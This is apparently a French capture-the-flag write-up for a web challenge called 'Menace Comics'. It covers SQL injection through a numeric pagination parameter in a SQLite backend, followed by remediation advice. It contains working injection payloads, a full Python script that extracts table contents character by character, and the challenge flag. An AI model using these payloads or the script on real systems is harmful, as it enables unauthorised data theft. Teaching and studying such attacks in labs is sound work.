---
title: "Hack The Holidays CTF 2026 : Menace Comics (Web, Injection SQL)"
description: "Un paramètre de pagination qui renvoie le résultat de n'importe quelle sous-requête SQLite."
date: 2026-12-28 20:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, sqli, sql-injection, sqlite]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection SQL (oracle numérique SQLite) |
| **Difficulté** | Easy (250 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{3d8388ee4956099b7adc7ef29ca7ef9c}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### Injection SQL via un oracle numérique dans le catalogue

**Présentation.** Menace Comics est un catalogue de bandes dessinées en ligne. La page d'accueil liste des articles avec un identifiant du type `MNC-<numéro>` et accepte un paramètre de pagination `?start=<N>`. Dès qu'un paramètre numérique est injecté dans une requête de base de données, on pense injection SQL, ici dans un backend SQLite.

**Reconnaissance.** En jouant avec `start`, on constate qu'il contrôle quel article apparaît en premier (une sorte d'OFFSET). En lui passant non pas un nombre mais une expression, on observe que le serveur l'évalue :

![L'oracle numérique via start](/assets/img/posts/hack-the-holidays-2026/menace-comics/fig1_oracle.png){: .shadow .rounded-10 }

```
?start=1       -> premier article : MNC-2
?start=1+1     -> premier article : MNC-3      (donc 1+1 a ete calcule = 2)
?start=(SELECT 3) -> MNC-4
```

Autrement dit, la valeur rendue dans `MNC-<n>` dépend du résultat SQL de notre expression : `n = <expr> + 1`. C'est un oracle numérique : le serveur nous renvoie, en clair, le résultat de n'importe quelle sous-requête scalaire. C'est une injection SQL (SQLite), exploitable en extraction directe (presque in-band).

**La vulnérabilité : `start` injecté sans paramétrage.** Le paramètre `start` est concaténé dans la requête (quelque chose comme `... LIMIT 1 OFFSET <start>` ou `... WHERE id > <start>`), sans requête préparée. On peut donc y mettre une sous-requête et lire son résultat via l'identifiant affiché. Comme SQLite expose `sqlite_master`, on cartographie d'abord la base :

```sql
?start=(SELECT count(*) FROM sqlite_master WHERE type='table')
?start=(SELECT ... name ... FROM sqlite_master ... LIMIT 1 OFFSET i)
```

On découvre une table `staff_notes` (notes internes) avec une colonne `note`. C'est la cible.

**Exploitation : extraction caractère par caractère.** L'oracle ne renvoie qu'un nombre. Pour lire une chaîne (le contenu de `note`), on la convertit en nombres avec les fonctions SQLite : `length(expr)` pour la longueur, `unicode(substr(expr, pos, 1))` pour le code du caractère à la position `pos`. On reconstitue la note caractère par caractère :

```sql
?start=(length((SELECT note FROM staff_notes LIMIT 1)))
?start=(unicode(substr((SELECT note FROM staff_notes LIMIT 1), POS, 1)))
```

En parallélisant les positions, l'extraction est rapide. La note interne contient le flag.

![Extraction du flag depuis staff_notes](/assets/img/posts/hack-the-holidays-2026/menace-comics/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{3d8388ee4956099b7adc7ef29ca7ef9c}`

### Exploit final (script A vers Z)

`exploit.py` utilise l'oracle `MNC-<n>` comme primitive de lecture : il confirme l'injection (`1+1`), compte les lignes de `staff_notes`, puis exfiltre la colonne `note` caractère par caractère (via `length`/`unicode`/`substr`) et en extrait le flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Menace Comics" (Hack The Holiday's 2026, EASY, 250 pts)
--------------------------------------------------------------------------------
Catalogue de BD. Le parametre ?start=<N> est injecte dans une requete SQLite
(utilise comme OFFSET / valeur numerique). Il n'est pas parametre : on peut y
mettre une EXPRESSION SQL. Le premier article affiche renvoie un identifiant
"MNC-<n>" ou n depend de la valeur de start -> ORACLE NUMERIQUE : le serveur
nous renvoie le resultat d'une sous-requete. On exfiltre ainsi, chiffre par
chiffre, le contenu de la table staff_notes (colonne note) = le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, time, requests
from concurrent.futures import ThreadPoolExecutor

BASE = (sys.argv[1].rstrip("/") + "/") if len(sys.argv) > 1 else "http://localhost/"
S = requests.Session(); S.headers["User-Agent"] = "Mozilla/5.0"

def direct(expr):
    """Renvoie la valeur numerique de `expr` evaluee cote SQLite (via l'oracle MNC-<n>)."""
    for _ in range(3):
        try:
            r = S.get(BASE, params={"start": expr}, timeout=30)
            m = re.search(r"MNC-(\d+)", r.text)
            if m:
                return int(m.group(1)) - 1
        except Exception:
            time.sleep(0.4)
    return None

def get_len(expr):
    return direct(f"(length({expr}))")

def get_str(expr):
    n = get_len(expr)
    if not n:
        return ""
    chars = [None] * n
    def one(pos):
        return pos, direct(f"(unicode(substr(({expr}),{pos},1)))")
    with ThreadPoolExecutor(max_workers=8) as ex:
        for pos, code in ex.map(one, range(1, n + 1)):
            chars[pos - 1] = chr(code) if code else "?"
    return "".join(chars)

def main():
    # 1) confirmer l'injection : start=1+1 doit decaler le catalogue
    print("[*] oracle 1+1 =>", direct("(1+1)"))
    # 2) exfiltrer les notes internes (la table a ete trouvee par enumeration
    #    de sqlite_master : table 'staff_notes', colonne 'note')
    n = direct("(SELECT count(*) FROM staff_notes)")
    print("[*] staff_notes :", n, "ligne(s)")
    for i in range(n or 0):
        note = get_str(f"(SELECT note FROM staff_notes ORDER BY id LIMIT 1 OFFSET {i})")
        print(f"[*] note[{i}] = {note!r}")
        m = re.search(r"WEBVERSE\{[^}]+\}", note or "")
        if m:
            print("\n[+] FLAG :", m.group(0)); return

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le paramètre `start` du catalogue est injecté sans paramétrage dans une requête SQLite, et la valeur rendue dans l'identifiant `MNC-<n>` reflète le résultat de l'expression fournie : on dispose donc d'un oracle qui renvoie le résultat de n'importe quelle sous-requête scalaire. On cartographie la base via `sqlite_master`, on repère la table `staff_notes`, puis on exfiltre sa colonne `note` caractère par caractère à l'aide de `length()`, `substr()` et `unicode()`. La note interne contient le flag.

**La logique derrière le challenge.** C'est une injection SQL (CWE-89), catégorie reine des vulnérabilités web. Le point intéressant est le canal d'exfiltration : il n'y a pas de message d'erreur ni de résultat textuel direct, mais un identifiant numérique calculé à partir de notre entrée. Cela suffit à construire un oracle : tout ce qui peut être réduit à un nombre (longueur, code d'un caractère, comparaison booléenne) peut être lu. Le challenge montre qu'une injection n'a pas besoin de renvoyer les données « en clair » pour être catastrophique : un simple reflet numérique transforme la base en livre ouvert. Stocker un secret dans une table (`staff_notes`) accessible par la même connexion aggrave l'impact.

**Comment corriger les failles.** La correction est le standard absolu : requêtes préparées / paramétrées (placeholders liés) pour toute entrée utilisateur, y compris les paramètres « numériques » comme `start`, avec en plus une validation de type (forcer `start` à être un entier positif borné) et le rejet de toute valeur non conforme. Il ne faut jamais concaténer une entrée dans une requête SQL. En défense en profondeur : limiter les droits du compte base de données (lecture seule sur les seules tables nécessaires, pas d'accès aux tables internes comme `staff_notes` depuis le contexte catalogue), ne pas exposer de valeurs calculées à partir d'entrées non fiables, et ne pas stocker de secrets en clair dans des tables requêtables par le front. Un WAF peut aider, mais ne remplace pas le paramétrage.

---

*Challenge résolu par **0xR3v3ng3r***
